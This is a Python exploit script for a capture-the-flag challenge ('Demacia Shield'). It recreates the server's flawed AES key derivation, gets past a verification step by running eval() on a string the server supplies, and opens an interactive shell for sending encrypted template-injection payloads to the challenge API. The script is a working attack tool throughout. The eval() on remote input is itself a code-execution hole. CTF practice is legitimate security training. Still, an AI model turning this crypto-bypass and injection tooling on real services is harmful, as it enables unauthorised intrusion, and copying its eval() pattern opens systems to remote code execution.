#!/usr/bin/env python3
"""Demacia Shield (FIND-IT 2026): interactive shell against /api/analyze.

The backend derives its AES-128 key/IV from sha256("None:" + session_seed)
because of a state desync bug, so requests can be encrypted client-side.
"""

import base64
import hashlib

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE_URL = "http://challctf.find-it.id:7401"


def encrypt_payload(plaintext: str, session_seed: str) -> str:
    f_string = f"None:{session_seed}"
    digest = hashlib.sha256(f_string.encode("utf-8")).digest()
    key = digest[:16]
    iv = digest[16:32]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    padded_data = pad(plaintext.encode("utf-8"), AES.block_size)
    ciphertext = cipher.encrypt(padded_data)
    return base64.b64encode(ciphertext).decode("utf-8")


def interactive_shell() -> None:
    s = requests.Session()
    s.headers.update(
        {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
    )
    print("[*] Inisialisasi sesi & bypass WAF...")
    r_init = s.post(f"{BASE_URL}/api/init").json()
    sid = r_init["session_id"]
    seed = r_init["session_seed"]
    ans = eval(r_init["challenge"])  # noqa: S307 - provided by the challenge server
    s.post(f"{BASE_URL}/api/verify", json={"answer": ans, "session_id": sid})
    print(f"[+] Sesi terverifikasi! (Session ID: {sid[:8]}...)")
    print("-" * 50)
    print("DEMACIA SECRET SHELL - ketik 'exit' untuk keluar")
    print("Tips: mulai dengan menguji payload SSTI: {{7*7}}")
    print("-" * 50)
    while True:
        try:
            cmd = input("\n[Demacia] > ")
            if cmd.lower() in ["exit", "quit"]:
                break
            if not cmd.strip():
                continue
            enc_str = encrypt_payload(cmd, seed)
            res = s.post(f"{BASE_URL}/api/analyze", json={"session_id": sid, "payload": enc_str})
            print(f"Response : {res.text}")
        except KeyboardInterrupt:
            break
        except Exception as exc:  # noqa: BLE001
            print(f"[!] Error: {exc}")


if __name__ == "__main__":
    interactive_shell()
